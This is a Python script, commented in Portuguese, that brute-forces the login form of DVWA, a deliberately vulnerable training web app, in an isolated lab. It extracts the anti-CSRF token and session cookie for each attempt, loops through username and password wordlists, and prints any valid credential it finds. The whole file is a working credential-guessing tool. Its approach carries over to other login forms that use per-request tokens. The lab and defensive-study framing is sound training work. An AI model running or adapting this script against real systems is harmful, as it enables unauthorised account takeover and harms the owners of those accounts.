#!/usr/bin/env python3
"""
dvwa_bruteforce.py

Automação de tentativas de login contra o formulário do DVWA (Security Level = Low),
em ambiente de laboratório isolado, para fins de estudo de prevenção a força bruta.

Documentado como alternativa ao módulo `web-form` do Medusa, pois trata de forma
explícita o cookie de sessão (PHPSESSID) e o token anti-CSRF (user_token) exigidos
pelo DVWA a cada tentativa de login.

USO (apenas em laboratório próprio, autorizado):
    python3 dvwa_bruteforce.py http://192.168.56.20/dvwa ../wordlists/usuarios.txt ../wordlists/senhas.txt
"""

import sys
import re
import time
import requests

def extrair_token(html: str) -> str:
    match = re.search(r"user_token'\s+value='([a-f0-9]+)'", html)
    if not match:
        match = re.search(r'name="user_token" value="([a-f0-9]+)"', html)
    return match.group(1) if match else ""

def tentar_login(base_url: str, session: requests.Session, usuario: str, senha: str) -> bool:
    login_url = f"{base_url}/login.php"

    # Passo 1: pegar a pagina de login para extrair o token CSRF atual
    resp = session.get(login_url)
    token = extrair_token(resp.text)

    # Passo 2: enviar a tentativa de login
    payload = {
        "username": usuario,
        "password": senha,
        "Login": "Login",
        "user_token": token,
    }
    resp = session.post(login_url, data=payload, allow_redirects=True)

    # Login bem-sucedido no DVWA costuma redirecionar para index.php sem "login failed"
    return "login.php" not in resp.url and "incorrect" not in resp.text.lower()

def main():
    if len(sys.argv) != 4:
        print(f"Uso: {sys.argv[0]} <URL_BASE_DVWA> <wordlist_usuarios> <wordlist_senhas>")
        sys.exit(1)

    base_url = sys.argv[1].rstrip("/")
    usuarios = [l.strip() for l in open(sys.argv[2]) if l.strip()]
    senhas = [l.strip() for l in open(sys.argv[3]) if l.strip()]

    for usuario in usuarios:
        for senha in senhas:
            session = requests.Session()
            try:
                sucesso = tentar_login(base_url, session, usuario, senha)
            except requests.RequestException as exc:
                print(f"[!] Erro de conexao: {exc}")
                continue

            status = "SUCESSO" if sucesso else "falhou"
            print(f"[{status}] usuario={usuario} senha={senha}")

            if sucesso:
                print(f"\n[+] Credencial valida encontrada: {usuario}:{senha}\n")
                return

            time.sleep(0.2)  # pequena pausa para nao sobrecarregar a VM alvo

    print("[-] Nenhuma credencial valida encontrada na wordlist fornecida.")

if __name__ == "__main__":
    main()
